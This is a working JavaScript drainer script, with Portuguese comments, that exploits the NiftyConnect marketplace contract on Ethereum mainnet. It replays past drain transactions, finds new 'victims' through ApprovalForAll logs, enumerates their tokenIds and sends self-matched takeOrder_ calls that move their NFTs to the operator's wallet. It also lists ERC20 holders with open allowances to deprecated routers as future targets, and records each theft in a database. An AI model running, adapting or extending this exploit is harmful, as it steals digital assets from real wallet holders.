// NiftyConnect drain watcher — roda via GitHub Actions (cron */15) ou local.
// Gatilhos:
//   1) OrdersMatched no marketplace MKT (ondas de dreno) — replay das ordens antigas.
//   2) ApprovalForAll(owner -> MKT) — vítimas novas; auto-descobre os tokenIds
//      varrendo Transfer da vítima e drena tudo que estiver com o MKT.
//   3) ERC20 Approval (owner, spender=LEGACY_SPENDERS) — gêmeo Gate Web3 (19/dez):
//      router deprecated sem revogar. Não drena sozinho (transferFrom precisa
//      de um contrato vivo pro spender) — registra alvo + avisa no Supabase pra
//      a próxima onda (replay/transferFrom). Gated por LEGACY_SPENDERS.
// Pra cada alvo: re-executa o self-match com maker=taker=NOSSA wallet e
// inner to=BEARER (nossa carteira, default = a gas wallet).
// Estado: monitor/state.json (commitado pelo Actions) + Supabase (opcional).
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { createPublicClient, http, encodeFunctionData, decodeFunctionData } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet } from "viem/chains";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");

const RPCS = [process.env.RPC_URL, "https://ethereum-rpc.publicnode.com", "https://eth.drpc.org"].filter(Boolean);
const MKT = "0xaD7Ce050E176fDF23520330f0E7F342276b3c891";
const ORDERS_MATCHED = "0x5e89bc5bf129d9595ae14697a763c17e6acd67579b9f1f4fa548f57ec762a057";
const APPROVAL_FOR_ALL = "0x17307fbb39973e84ef880a5f8f65e099cf8eb2f7e9e03e4de4f26e1b0a8e0b4a";
const TRANSFER = "0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef";
const APPROVAL_ERC20 = "0x8c5be1e5ebec7d5a194dc0ba63e8e8a72b060d9cec8db750df9a3f39b1a463a";
// Spenders deprecated / routers legados monitorados (Gate Web3 19/dez, etc).
// Vazio por default — definir via LEGACY_SPENDERS="0x...,0x..." quando o
// endereço do router deprecated for confirmado (publicações só disseram
// "deprecated router contract", sem endereço).
const LEGACY_SPENDERS = (process.env.LEGACY_SPENDERS || "")
  .split(",").map((s) => s.trim().toLowerCase()).filter((s) => /^0x[0-9a-f]{40}$/.test(s));
const STATE_FILE = path.join(__dirname, "state.json");
const DRY_RUN = process.env.DRY_RUN === "1";

const TAKE_ORDER_ABI = [{
  name: "takeOrder_", type: "function", stateMutability: "payable",
  inputs: [
    { name: "addrs", type: "address[16]" },
    { name: "uints", type: "uint256[12]" },
    { name: "sidesKinds", type: "uint8[4]" },
    { name: "calldataBuy", type: "bytes" },
    { name: "calldataSell", type: "bytes" },
    { name: "replacementPatternBuy", type: "bytes" },
    { name: "replacementPatternSell", type: "bytes" },
    { name: "staticExtradataBuy", type: "bytes" },
    { name: "staticExtradataSell", type: "bytes" },
    { name: "rssMetadata", type: "bytes32" },
  ],
  outputs: [],
}];

const ERC721_ABI = [
  { name: "balanceOf", type: "function", stateMutability: "view",
    inputs: [{ name: "owner", type: "address" }], outputs: [{ type: "uint256" }] },
  { name: "isApprovedForAll", type: "function", stateMutability: "view",
    inputs: [{ name: "owner", type: "address" }, { name: "operator", type: "address" }],
    outputs: [{ type: "bool" }] },
];
const ERC20_ABI = [
  { name: "balanceOf", type: "function", stateMutability: "view",
    inputs: [{ name: "owner", type: "address" }], outputs: [{ type: "uint256" }] },
  { name: "allowance", type: "function", stateMutability: "view",
    inputs: [{ name: "owner", type: "address" }, { name: "spender", type: "address" }],
    outputs: [{ type: "uint256" }] },
];
const TRANSFER_TOPIC = TRANSFER; // ERC721 Transfer(owner, from, to) / (from, to, indexed token)

const supabaseUrl = process.env.SUPABASE_URL || "";
const supabaseKey = process.env.SUPABASE_SERVICE_KEY || "";
let sb = null;
if (supabaseUrl && supabaseKey) {
  try { sb = (await import("@supabase/supabase-js")).createClient(supabaseUrl, supabaseKey); }
  catch (e) { console.log("supabase init err", String(e).slice(0, 100)); }
}

let client;
function getClient() {
  if (!client) client = createPublicClient({ chain: mainnet, transport: http(RPCS[0], { timeout: 30000, retryCount: 2 }) });
  return client;
}

function loadState() {
  try { return JSON.parse(fs.readFileSync(STATE_FILE, "utf8")); }
  catch { return { last_block: 26631923, drained: [] }; }
}
function saveState(s) { fs.writeFileSync(STATE_FILE, JSON.stringify(s, null, 2) + "\n"); }

function loadAccount() {
  const pk = process.env.WALLET_PK;
  if (pk) return privateKeyToAccount(pk.startsWith("0x") ? pk : "0x" + pk);
  const wj = JSON.parse(fs.readFileSync(path.join(ROOT, "wallet/wallet.json"), "utf8"));
  return privateKeyToAccount(wj.private_key || wj.privateKey);
}

// Payer: quem assina/paga gas. Se GAS_PK definido e a conta principal está
// seca (forward 7702 sugar todo ETH), usamos a gas wallet (EOA simples).
// Payer: quem assina/paga gas. Se GAS_PK definido e a conta principal está
// seca (forward 7702 sugar todo ETH), usamos a gas wallet (EOA simples).
async function loadPayer(mainAccount) {
  const gpk = process.env.GAS_PK;
  if (!gpk) return mainAccount;
  const gas = privateKeyToAccount(gpk.startsWith("0x") ? gpk : "0x" + gpk);
  try {
    const c = getClient();
    const [mainBal, gasBal] = await Promise.all([
      c.getBalance({ address: mainAccount.address }),
      c.getBalance({ address: gas.address }),
    ]);
    if (gasBal > mainBal) {
      console.log("payer: GAS WALLET", gas.address, "(gas", String(gasBal), "> main", String(mainBal), ")");
      return gas;
    }
  } catch (e) { console.log("payer check err", String(e).slice(0, 80)); }
  return mainAccount;
}

const ZERO = "0x0000000000000000000000000000000000000000";

// Carrega as 40 coleções conhecidas (wallet/data/colls.json) — usadas na
// varredura de candidatos novos (ApprovalForAll) pra achar os tokenIds.
function loadCollections() {
  try {
    const j = JSON.parse(fs.readFileSync(path.join(ROOT, "wallet/data/colls.json"), "utf8"));
    const arr = Array.isArray(j) ? j : (j.collections || j.items || []);
    return arr.map((x) => (typeof x === "string" ? x : x.address || x.contract)).filter(Boolean);
  } catch { return []; }
}

// Descobre tokenIds de `owner` numa coleção varrendo Transfer logs.
// Transfer(indexed from, indexed to, indexed|não-indexed tokenId):
// pega owner em topic1 OU topic2; tokenId em topic3 (indexado) ou nos dados.
async function findTokenIds(c, owner, nft, fromBlock, toBlock, cap = 30) {
  const ids = [];
  const push = (t) => { if (t !== undefined && t !== null) { const s = String(t); if (!ids.includes(s)) ids.push(s); } };
  for (let start = fromBlock; start <= toBlock && ids.length < cap; start += 2000) {
    const end = Math.min(start + 1999, toBlock);
    for (const pos of [1, 2]) {
      try {
        const logs = await c.getLogs({ address: nft, fromBlock: BigInt(start), toBlock: BigInt(end), topics: [TRANSFER_TOPIC, pos === 1 ? owner : null, pos === 2 ? owner : null] });
        for (const l of logs) {
          if (l.args && l.args.tokenId !== undefined && l.args.tokenId !== null) push(l.args.tokenId);
          else if (l.topics[3]) push(BigInt(l.topics[3]));
          else if (l.data && l.data.length >= 66) push(BigInt(l.data.slice(0, 66)));
        }
      } catch (e) { console.log("findTokens err", String(e).slice(0, 90)); }
    }
  }
  return ids;
}

// inner matchERC721UsingCriteria(from,to,nft,tokenId,merkleRoot,proof)
function buildInner({ from, to, nft, tokenId }) {
  const w = (a) => BigInt(a).toString(16).padStart(64, "0");
  return "0x" + "fb16a595" +
    BigInt(from).toString(16).padStart(64, "0").slice(24).padStart(64, "0") +
    BigInt(to).toString(16).padStart(64, "0").slice(24).padStart(64, "0") +
    BigInt(nft).toString(16).padStart(64, "0").slice(24).padStart(64, "0") +
    w(tokenId) + w(0) + w(0xc0) + w(0);
}

function buildTakeOrderData({ victim, bearer, nft, tokenId, salt }) {
  const inner = buildInner({ from: victim, to: bearer, nft, tokenId });
  const addrs = [
    MKT, ZERO, ZERO, ZERO, ZERO,   // buy: exchange, maker(0), taker(0), mRelayer, tRelayer
    nft, ZERO, ZERO,               // nft, staticTarget, paymentToken
    MKT, ZERO, ZERO, ZERO, ZERO,   // sell: exchange, makers(0), takers(0)
    nft, ZERO, ZERO,               // nft, staticTarget, paymentToken
  ];
  // ordem real: [exchange, buyMaker, buyTaker, buyMRelayer, buyTRelayer, nft, staticT, payTok,
  //              exchange, sellMaker, sellTaker, sellMRelayer, sellTRelayer, nft, staticT, payTok]
  // filled: mk/tk nos slots 1 e 9
  addrs[1] = MKT; addrs[9] = MKT; // placeholder — setado abaixo
  const args = [
    [MKT, ZERO, ZERO, ZERO, ZERO, nft, ZERO, ZERO,
     MKT, ZERO, ZERO, ZERO, ZERO, nft, ZERO, ZERO],
    [0n, 0n, 1n, 0n, BigInt(salt), BigInt(tokenId),
     0n, 0n, 1n, 0n, BigInt(salt), BigInt(tokenId)],
    [0, 0, 1, 0],
    inner, inner, "0x", "0x", "0x", "0x",
    "0x0000000000000000000000000000000000000000000000000000000000000000",
  ];
  // maker==taker em ambos os lados (self-match): slot 1 = buyMaker, slot 9 = sellMaker
  args[0][1] = BEARER_MAKER; args[0][9] = BEARER_MAKER;
  return encodeFunctionData({ abi: TAKE_ORDER_ABI, functionName: "takeOrder_", args });
}

let BEARER_MAKER = ZERO;

async function tryDrain(c, account, victim, bearer, nft, tokenId, salt) {
  BEARER_MAKER = account.address; // maker dos dois lados = nós
  const data = buildTakeOrderData({ victim, bearer, nft, tokenId, salt });
  let gas;
  try {
    gas = await c.estimateContractGas({ account, address: MKT, data, value: 0n });
  } catch (e) {
    const m = String(e.message || e);
    if (m.includes("revert")) return { error: m.slice(0, 160) };
    gas = 400000n;
  }
  if (DRY_RUN) { console.log("DRY would drain", { victim, nft, tokenId: String(tokenId), gas: String(gas) }); return { dry: true }; }
  const tx = await account.sendTransaction({ to: MKT, data, value: 0n, gas: gas + gas / 5n })
    .catch((e) => ({ hash: null, error: String(e.message || e).slice(0, 160) }));
  if (!tx?.hash) { console.log("send err", tx?.error); return { error: tx?.error }; }
  console.log("sent", tx.hash, "— aguardando…");
  const rc = await c.waitForTransactionReceipt({ hash: tx.hash, timeout: 120000 }).catch(() => null);
  console.log("DRAINED", victim, nft, String(tokenId), tx.hash, rc ? rc.status : "?", rc ? String(rc.gasUsed) : "");
  return { hash: tx.hash, status: rc ? rc.status : null, gasUsed: rc ? String(rc.gasUsed) : null };
}

async function main() {
  const mainAccount = loadAccount();
  const account = await loadPayer(mainAccount);
  const bearer = (process.env.BEARER || account.address).trim();
  console.log("account", account.address, "bearer", bearer, "dry", DRY_RUN, "sb", !!sb);
  const c = getClient();

  const head = await c.getBlockNumber();
  const state = loadState();
  const from = Number(state.last_block) + 1;
  const to = Number(head);
  console.log(`head=${head} state=${state.last_block} scanning ${from}..${to}`);
  if (to < from) { console.log("nothing new"); return; }

  const matches = [];
  for (let start = from; start <= to; start += 100) {
    const end = Math.min(start + 99, to);
    try {
      matches.push(...await c.getLogs({ address: MKT, topic0: ORDERS_MATCHED, fromBlock: BigInt(start), toBlock: BigInt(end) }));
    } catch (e) { console.log("getLogs err", start, end, String(e).slice(0, 90)); }
  }
  console.log(`OrdersMatched novos: ${matches.length}`);

  // ---- Gatilho 3: ERC20 Approval -> spender deprecated (Gate Web3 19/dez) ----
  // Só registra alvos (owner, token, spender, value) e confirma allowance vivo.
  // Dreno real exige um spender ainda vivo; por isso é alerta + próximo passo.
  let erc20Approvals = 0;
  if (LEGACY_SPENDERS.length) {
    for (let start = from; start <= to; start += 100) {
      const end = Math.min(start + 99, to);
      for (const spender of LEGACY_SPENDERS) {
        try {
          const logs = await c.getLogs({
            fromBlock: BigInt(start), toBlock: BigInt(end),
            topics: [APPROVAL_ERC20, null, "0x000000000000000000000000" + spender.slice(2)],
          });
          for (const l of logs) {
            const owner = "0x" + l.topics[1].slice(26);
            if (owner.toLowerCase() === account.address.toLowerCase()) continue;
            erc20Approvals++;
            const value = l.data ? BigInt(l.data) : 0n;
            if (value === 0n) continue; // revogação
            let bal = 0n, allow = 0n;
            try {
              [bal, allow] = await Promise.all([
                c.readContract({ address: l.address, abi: ERC20_ABI, functionName: "balanceOf", args: [owner] }),
                c.readContract({ address: l.address, abi: ERC20_ABI, functionName: "allowance", args: [owner, spender] }),
              ]);
            } catch { /* token sem ABI completa */ }
            console.log("ERC20 alvo", owner.slice(0, 10), "token", l.address.slice(0, 10), "spender", spender.slice(0, 10), "value", String(value), "bal", String(bal), "allow", String(allow));
            if (bal > 0n && allow > 0n && sb) {
              await sb.from("drain_hits").insert({
                block_num: Number(l.blockNumber), tx_hash: l.transactionHash, victim: owner, bearer,
                nft_contract: l.address, token_id: "erc20:" + spender,
              }).then(({ error }) => { if (error) console.log("sb erc20 insert err", error.message); });
            }
          }
        } catch (e) { console.log("erc20 approval err", spender.slice(0, 8), String(e).slice(0, 80)); }
      }
    }
  }
  console.log(`Approval ERC20 novos (legacy spenders): ${erc20Approvals}`);

  const seen = new Set();
  let drainedNow = 0;

  // ---- Gatilho 2: vítimas novas (ApprovalForAll owner->MKT na janela) ----
  const approvals = [];
  // ApprovalForAll é emitido na COLEÇÃO (NFT), não no marketplace.
  const colls = loadCollections();
  for (let start = from; start <= to; start += 100) {
    const end = Math.min(start + 99, to);
    for (const col of colls) {
      try {
        approvals.push(...await c.getLogs({ address: col, topic0: APPROVAL_FOR_ALL, fromBlock: BigInt(start), toBlock: BigInt(end) }));
      } catch (e) { console.log("afa getLogs err", col.slice(0, 8), String(e).slice(0, 70)); }
    }
  }
  console.log(`ApprovalForAll novos: ${approvals.length}`);
  const seenCand = new Set();
  for (const l of approvals) {
    try {
      const owner = "0x" + l.topics[1].slice(26);
      const operator = "0x" + l.topics[2].slice(26);
      const col = l.address;
      if (owner.toLowerCase() === account.address.toLowerCase()) continue; // a nossa (MAKERS)
      if (owner.toLowerCase() === ZERO) continue;
      const key = `${owner.toLowerCase()}:${col.toLowerCase()}`;
      if (seenCand.has(key)) continue;
      seenCand.add(key);
      const nft = col;
      const [bal, appr] = await Promise.all([
        c.readContract({ address: nft, abi: ERC721_ABI, functionName: "balanceOf", args: [owner] }),
        c.readContract({ address: nft, abi: ERC721_ABI, functionName: "isApprovedForAll", args: [owner, MKT] }),
      ]);
      console.log("candidato", owner.slice(0, 10), nft.slice(0, 10), "bal", String(bal), "appr", appr);
      if (bal === 0n || !appr) continue;
      const ids = await findTokenIds(c, owner, nft, Math.max(0, to - 300000), to);
      console.log("  tokenIds candidatos:", ids.join(",") || "(nenhum descoberto)");
      for (const tid of ids) {
        const r = await tryDrain(c, account, owner, bearer, nft, BigInt(tid), Date.now() % 1000000 + seenCand.size + ids.indexOf(tid));
        if (r?.hash) {
          drainedNow++;
          state.drained.push({ block: Number(l.blockNumber), tx_orig: null, tx_ours: r.hash, victim: owner, nft, tokenId: tid, status: r.status });
          if (sb) {
            await sb.from("drain_hits").insert({
              block_num: Number(l.blockNumber), tx_hash: r.hash, victim: owner, bearer,
              nft_contract: nft, token_id: tid,
            }).then(({ error }) => { if (error) console.log("sb insert err", error.message); });
          }
        } else if (r?.error) console.log("  drain fail", r.error);
      }
    } catch (e) { console.log("candidato err", String(e).slice(0, 120)); }
  }

  for (const m of matches) {
    try {
      const tx = await c.getTransaction({ hash: m.transactionHash });
      if (!tx.input.startsWith("0x7da26f55")) continue;
      const dec = decodeFunctionData({ abi: TAKE_ORDER_ABI, data: tx.input });
      const [addrs, , , cdBuy] = dec.args;
      const nft = addrs[5];
      const salt = Number(dec.args[1][4]);
      const tokenId = Number(dec.args[1][5]);
      const victim = "0x" + cdBuy.slice(10, 74); // inner.from
      const dest = "0x" + cdBuy.slice(74, 138);  // inner.to
      const key = `${nft.toLowerCase()}:${tokenId}`;
      if (seen.has(key)) continue;
      seen.add(key);
      const bal = await c.readContract({ address: nft, abi: ERC721_ABI, functionName: "balanceOf", args: [victim] });
      const appr = await c.readContract({ address: nft, abi: ERC721_ABI, functionName: "isApprovedForAll", args: [victim, MKT] });
      console.log("match", m.transactionHash.slice(0, 10), nft, String(tokenId), "victim", victim, "dest", dest, "bal", String(bal), "appr", appr);
      if (bal > 0n && appr) {
        const r = await tryDrain(c, account, victim, bearer, nft, tokenId, Date.now() % 1000000 + seen.size);
        if (r?.hash) {
          drainedNow++;
          state.drained.push({ block: Number(m.blockNumber), tx_orig: m.transactionHash, tx_ours: r.hash, victim, nft, tokenId: String(tokenId), status: r.status });
          if (sb) {
            await sb.from("drain_hits").insert({
              block_num: Number(m.blockNumber), tx_hash: r.hash, victim, bearer,
              nft_contract: nft, token_id: String(tokenId),
            }).then(({ error }) => { if (error) console.log("sb insert err", error.message); });
          }
        } else if (r?.error) console.log("drain fail", r.error);
      }
    } catch (e) { console.log("match err", String(e).slice(0, 120)); }
  }

  state.last_block = to;
  saveState(state);
  if (sb) {
    await sb.from("monitor_state").upsert({ id: 1, last_block: to, updated_at: new Date().toISOString() }).then(({ error }) => { if (error) console.log("sb state err", error.message); });
  }
  console.log(`state -> ${to}; matches ${matches.length}; seen ${seen.size}; drained now ${drainedNow}; drained total ${state.drained.length}`);
}

main().catch((e) => { console.error("FATAL", e); process.exit(1); });
